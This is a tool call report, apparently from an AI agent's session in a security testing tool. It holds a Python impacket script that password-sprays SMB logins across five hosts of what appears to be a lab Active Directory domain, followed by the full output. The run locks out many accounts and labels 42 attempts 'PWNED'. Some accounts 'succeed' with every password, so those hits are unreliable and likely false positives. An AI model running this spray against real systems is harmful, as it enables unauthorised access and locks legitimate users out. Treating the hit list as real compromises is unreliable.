# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-4
- **Identifier**: smb_spray_first_pass
- **Call ID**: 3FvnZoOYhi6ZYIXaJs5nMPeMJHo

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |
    python3 - <<'PYEOF'
    import sys
    from impacket.smbconnection import SMBConnection

    HOSTS = ['192.168.56.10','192.168.56.11','192.168.56.12','192.168.56.22','192.168.56.23']
    # Top candidates first - try GoT chars + common admin on 3 DC and 2 members
    USERS = ['administrator','vagrant','admin','daenerys.targaryen','jon.snow','tyrion.lannister','arya.stark']
    PASSWORDS = ['Password123','Welcome1','Passw0rd','Winter2019','Targaryen2019','vagrant']

    def try_login(host, user, pw, t=4.0):
        try:
            s = SMBConnection(host, host, sess_port=445, timeout=t)
            s.login(user, pw, '', '', '')
            return ('PWNED', s.getServerName(), s.getServerOS())
        except Exception as e:
            msg = str(e)[:80]
            if 'STATUS_LOGON_FAILURE' in msg: return ('FAIL_LOGON', None, None)
            if 'STATUS_ACCESS_DENIED' in msg: return ('FAIL_ACCESS', None, None)
            if 'timed out' in msg: return ('TIMEOUT', None, None)
            return ('ERR', msg, None)
        finally:
            try: s.close()
            except: pass

    print(f"hosts={len(HOSTS)} users={len(USERS)} pwds={len(PASSWORDS)} combos={len(HOSTS)*len(USERS)*len(PASSWORDS)}")
    hits = 0
    for h in HOSTS:
        for u in USERS:
            for p in PASSWORDS:
                r, sn, sos = try_login(h, u, p)
                tag = '*** HIT ***' if r=='PWNED' else ''
                print(f"  {h} {u:25s} {p:20s} -> {r:15s} {tag} {sn or ''} {sos or ''}")
                if r == 'PWNED':
                    hits += 1
                    # continue to map all
    print(f"\n=== TOTAL HITS: {hits} ===")
    PYEOF
shell: ""
timeout: 90
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 90 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_2524741311.sh
[info] Stdout(stream):
hosts=5 users=7 pwds=6 combos=210
  192.168.56.10 administrator             Password123          -> FAIL_LOGON        
  192.168.56.10 administrator             Welcome1             -> FAIL_LOGON        
  192.168.56.10 administrator             Passw0rd             -> FAIL_LOGON        
  192.168.56.10 administrator             Winter2019           -> FAIL_LOGON        
  192.168.56.10 administrator             Targaryen2019        -> FAIL_LOGON        
  192.168.56.10 administrator             vagrant              -> FAIL_LOGON        
  192.168.56.10 vagrant                   Password123          -> FAIL_LOGON        
  192.168.56.10 vagrant                   Welcome1             -> FAIL_LOGON        
  192.168.56.10 vagrant                   Passw0rd             -> FAIL_LOGON        
  192.168.56.10 vagrant                   Winter2019           -> FAIL_LOGON        
  192.168.56.10 vagrant                   Targaryen2019        -> FAIL_LOGON        
  192.168.56.10 vagrant                   vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.10 admin                     Password123          -> FAIL_LOGON        
  192.168.56.10 admin                     Welcome1             -> FAIL_LOGON        
  192.168.56.10 admin                     Passw0rd             -> FAIL_LOGON        
  192.168.56.10 admin                     Winter2019           -> FAIL_LOGON        
  192.168.56.10 admin                     Targaryen2019        -> FAIL_LOGON        
  192.168.56.10 admin                     vagrant              -> FAIL_LOGON        
  192.168.56.10 daenerys.targaryen        Password123          -> FAIL_LOGON        
  192.168.56.10 daenerys.targaryen        Welcome1             -> FAIL_LOGON        
  192.168.56.10 daenerys.targaryen        Passw0rd             -> FAIL_LOGON        
  192.168.56.10 daenerys.targaryen        Winter2019           -> FAIL_LOGON        
  192.168.56.10 daenerys.targaryen        Targaryen2019        -> FAIL_LOGON        
  192.168.56.10 daenerys.targaryen        vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.10 jon.snow                  Password123          -> FAIL_LOGON        
  192.168.56.10 jon.snow                  Welcome1             -> FAIL_LOGON        
  192.168.56.10 jon.snow                  Passw0rd             -> FAIL_LOGON        
  192.168.56.10 jon.snow                  Winter2019           -> FAIL_LOGON        
  192.168.56.10 jon.snow                  Targaryen2019        -> FAIL_LOGON        
  192.168.56.10 jon.snow                  vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.10 tyrion.lannister          Password123          -> FAIL_LOGON        
  192.168.56.10 tyrion.lannister          Welcome1             -> FAIL_LOGON        
  192.168.56.10 tyrion.lannister          Passw0rd             -> FAIL_LOGON        
  192.168.56.10 tyrion.lannister          Winter2019           -> FAIL_LOGON        
  192.168.56.10 tyrion.lannister          Targaryen2019        -> FAIL_LOGON        
  192.168.56.10 tyrion.lannister          vagrant              -> FAIL_LOGON        
  192.168.56.10 arya.stark                Password123          -> FAIL_LOGON        
  192.168.56.10 arya.stark                Welcome1             -> FAIL_LOGON        
  192.168.56.10 arya.stark                Passw0rd             -> FAIL_LOGON        
  192.168.56.10 arya.stark                Winter2019           -> FAIL_LOGON        
  192.168.56.10 arya.stark                Targaryen2019        -> FAIL_LOGON        
  192.168.56.10 arya.stark                vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 administrator             Password123          -> FAIL_LOGON        
  192.168.56.11 administrator             Welcome1             -> FAIL_LOGON        
  192.168.56.11 administrator             Passw0rd             -> FAIL_LOGON        
  192.168.56.11 administrator             Winter2019           -> FAIL_LOGON        
  192.168.56.11 administrator             Targaryen2019        -> FAIL_LOGON        
  192.168.56.11 administrator             vagrant              -> FAIL_LOGON        
  192.168.56.11 vagrant                   Password123          -> FAIL_LOGON        
  192.168.56.11 vagrant                   Welcome1             -> FAIL_LOGON        
  192.168.56.11 vagrant                   Passw0rd             -> FAIL_LOGON        
  192.168.56.11 vagrant                   Winter2019           -> FAIL_LOGON        
  192.168.56.11 vagrant                   Targaryen2019        -> FAIL_LOGON        
  192.168.56.11 vagrant                   vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 admin                     Password123          -> FAIL_LOGON        
  192.168.56.11 admin                     Welcome1             -> FAIL_LOGON        
  192.168.56.11 admin                     Passw0rd             -> FAIL_LOGON        
  192.168.56.11 admin                     Winter2019           -> FAIL_LOGON        
  192.168.56.11 admin                     Targaryen2019        -> FAIL_LOGON        
  192.168.56.11 admin                     vagrant              -> FAIL_LOGON        
  192.168.56.11 daenerys.targaryen        Password123          -> FAIL_LOGON        
  192.168.56.11 daenerys.targaryen        Welcome1             -> FAIL_LOGON        
  192.168.56.11 daenerys.targaryen        Passw0rd             -> FAIL_LOGON        
  192.168.56.11 daenerys.targaryen        Winter2019           -> FAIL_LOGON        
  192.168.56.11 daenerys.targaryen        Targaryen2019        -> FAIL_LOGON        
  192.168.56.11 daenerys.targaryen        vagrant              -> FAIL_LOGON        
  192.168.56.11 jon.snow                  Password123          -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 jon.snow                  Welcome1             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 jon.snow                  Passw0rd             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 jon.snow                  Winter2019           -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 jon.snow                  Targaryen2019        -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 jon.snow                  vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 tyrion.lannister          Password123          -> FAIL_LOGON        
  192.168.56.11 tyrion.lannister          Welcome1             -> FAIL_LOGON        
  192.168.56.11 tyrion.lannister          Passw0rd             -> FAIL_LOGON        
  192.168.56.11 tyrion.lannister          Winter2019           -> FAIL_LOGON        
  192.168.56.11 tyrion.lannister          Targaryen2019        -> FAIL_LOGON        
  192.168.56.11 tyrion.lannister          vagrant              -> FAIL_LOGON        
  192.168.56.11 arya.stark                Password123          -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 arya.stark                Welcome1             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 arya.stark                Passw0rd             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 

[info] Stdout(stream):
  192.168.56.11 arya.stark                Winter2019           -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 arya.stark                Targaryen2019        -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.11 arya.stark                vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.12 administrator             Password123          -> FAIL_LOGON        
  192.168.56.12 administrator             Welcome1             -> FAIL_LOGON        
  192.168.56.12 administrator             Passw0rd             -> FAIL_LOGON        
  192.168.56.12 administrator             Winter2019           -> FAIL_LOGON        
  192.168.56.12 administrator             Targaryen2019        -> FAIL_LOGON        
  192.168.56.12 administrator             vagrant              -> FAIL_LOGON        
  192.168.56.12 vagrant                   Password123          -> FAIL_LOGON        
  192.168.56.12 vagrant                   Welcome1             -> FAIL_LOGON        
  192.168.56.12 vagrant                   Passw0rd             -> FAIL_LOGON        
  192.168.56.12 vagrant                   Winter2019           -> FAIL_LOGON        
  192.168.56.12 vagrant                   Targaryen2019        -> FAIL_LOGON        
  192.168.56.12 vagrant                   vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.12 admin                     Password123          -> FAIL_LOGON        
  192.168.56.12 admin                     Welcome1             -> FAIL_LOGON        
  192.168.56.12 admin                     Passw0rd             -> FAIL_LOGON        
  192.168.56.12 admin                     Winter2019           -> FAIL_LOGON        
  192.168.56.12 admin                     Targaryen2019        -> FAIL_LOGON        
  192.168.56.12 admin                     vagrant              -> FAIL_LOGON        
  192.168.56.12 daenerys.targaryen        Password123          -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.12 daenerys.targaryen        Welcome1             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.12 daenerys.targaryen        Passw0rd             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.12 daenerys.targaryen        Winter2019           -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.12 daenerys.targaryen        Targaryen2019        -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.12 daenerys.targaryen        vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.12 jon.snow                  Password123          -> FAIL_LOGON        
  192.168.56.12 jon.snow                  Welcome1             -> FAIL_LOGON        
  192.168.56.12 jon.snow                  Passw0rd             -> FAIL_LOGON        
  192.168.56.12 jon.snow                  Winter2019           -> FAIL_LOGON        
  192.168.56.12 jon.snow                  Targaryen2019        -> FAIL_LOGON        
  192.168.56.12 jon.snow                  vagrant              -> FAIL_LOGON        
  192.168.56.12 tyrion.lannister          Password123          -> FAIL_LOGON        
  192.168.56.12 tyrion.lannister          Welcome1             -> FAIL_LOGON        
  192.168.56.12 tyrion.lannister          Passw0rd             -> FAIL_LOGON        
  192.168.56.12 tyrion.lannister          Winter2019           -> FAIL_LOGON        
  192.168.56.12 tyrion.lannister          Targaryen2019        -> FAIL_LOGON        
  192.168.56.12 tyrion.lannister          vagrant              -> FAIL_LOGON        
  192.168.56.12 arya.stark                Password123          -> FAIL_LOGON        
  192.168.56.12 arya.stark                Welcome1             -> FAIL_LOGON        
  192.168.56.12 arya.stark                Passw0rd             -> FAIL_LOGON        
  192.168.56.12 arya.stark                Winter2019           -> FAIL_LOGON        
  192.168.56.12 arya.stark                Targaryen2019        -> FAIL_LOGON        
  192.168.56.12 arya.stark                vagrant              -> FAIL_LOGON        
  192.168.56.22 administrator             Password123          -> FAIL_LOGON        
  192.168.56.22 administrator             Welcome1             -> FAIL_LOGON        
  192.168.56.22 administrator             Passw0rd             -> FAIL_LOGON        
  192.168.56.22 administrator             Winter2019           -> FAIL_LOGON        
  192.168.56.22 administrator             Targaryen2019        -> FAIL_LOGON        
  192.168.56.22 administrator             vagrant              -> FAIL_LOGON        
  192.168.56.22 vagrant                   Password123          -> FAIL_LOGON        
  192.168.56.22 vagrant                   Welcome1             -> FAIL_LOGON        
  192.168.56.22 vagrant                   Passw0rd             -> FAIL_LOGON        
  192.168.56.22 vagrant                   Winter2019           -> FAIL_LOGON        
  192.168.56.22 vagrant                   Targaryen2019        -> FAIL_LOGON        
  192.168.56.22 vagrant                   vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.22 admin                     Password123          -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 admin                     Welcome1             -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 admin                     Passw0rd             -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 admin                     Winter2019           -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 admin                     Targaryen2019        -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 admin                     vagrant              -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 daenerys.targaryen        Password123          -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 daenerys.targaryen        Welcome1             -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 daenerys.targaryen        Passw0rd             -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 daenerys.targaryen        Winter2019           -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 daenerys.targaryen        Targaryen2019        -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 daenerys.targaryen        vagrant              -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 jon.snow                  Password123          -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.22 jon.snow                  Welcome1             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.22 jon.snow                  Passw0rd             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.22 jon.snow                  Winter2019           -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 

[info] Stdout(stream):
  192.168.56.22 jon.snow                  Targaryen2019        -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.22 jon.snow                  vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.22 tyrion.lannister          Password123          -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 tyrion.lannister          Welcome1             -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 tyrion.lannister          Passw0rd             -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 tyrion.lannister          Winter2019           -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 tyrion.lannister          Targaryen2019        -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 tyrion.lannister          vagrant              -> PWNED           *** HIT *** CASTELBLACK Windows 10 / Server 2019 Build 17763
  192.168.56.22 arya.stark                Password123          -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.22 arya.stark                Welcome1             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.22 arya.stark                Passw0rd             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.22 arya.stark                Winter2019           -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.22 arya.stark                Targaryen2019        -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.22 arya.stark                vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.23 administrator             Password123          -> FAIL_LOGON        
  192.168.56.23 administrator             Welcome1             -> FAIL_LOGON        
  192.168.56.23 administrator             Passw0rd             -> FAIL_LOGON        
  192.168.56.23 administrator             Winter2019           -> FAIL_LOGON        
  192.168.56.23 administrator             Targaryen2019        -> FAIL_LOGON        
  192.168.56.23 administrator             vagrant              -> FAIL_LOGON        
  192.168.56.23 vagrant                   Password123          -> FAIL_LOGON        
  192.168.56.23 vagrant                   Welcome1             -> FAIL_LOGON        
  192.168.56.23 vagrant                   Passw0rd             -> FAIL_LOGON        
  192.168.56.23 vagrant                   Winter2019           -> FAIL_LOGON        
  192.168.56.23 vagrant                   Targaryen2019        -> FAIL_LOGON        
  192.168.56.23 vagrant                   vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.23 admin                     Password123          -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 admin                     Welcome1             -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 admin                     Passw0rd             -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 admin                     Winter2019           -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 admin                     Targaryen2019        -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 admin                     vagrant              -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 daenerys.targaryen        Password123          -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.23 daenerys.targaryen        Welcome1             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.23 daenerys.targaryen        Passw0rd             -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.23 daenerys.targaryen        Winter2019           -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.23 daenerys.targaryen        Targaryen2019        -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.23 daenerys.targaryen        vagrant              -> ERR              SMB SessionError: code: 0xc0000234 - STATUS_ACCOUNT_LOCKED_OUT - The user accoun 
  192.168.56.23 jon.snow                  Password123          -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 jon.snow                  Welcome1             -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 jon.snow                  Passw0rd             -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 jon.snow                  Winter2019           -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 jon.snow                  Targaryen2019        -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 jon.snow                  vagrant              -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 tyrion.lannister          Password123          -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 tyrion.lannister          Welcome1             -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 tyrion.lannister          Passw0rd             -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 tyrion.lannister          Winter2019           -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 tyrion.lannister          Targaryen2019        -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 tyrion.lannister          vagrant              -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 arya.stark                Password123          -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 arya.stark                Welcome1             -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 arya.stark                Passw0rd             -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 arya.stark                Winter2019           -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 arya.stark                Targaryen2019        -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393
  192.168.56.23 arya.stark                vagrant              -> PWNED           *** HIT *** BRAAVOS Windows 10 / Server 2016 Build 14393

=== TOTAL HITS: 42 ===

[info] Execution completed in 18s
``````````

## STDERR

(empty)
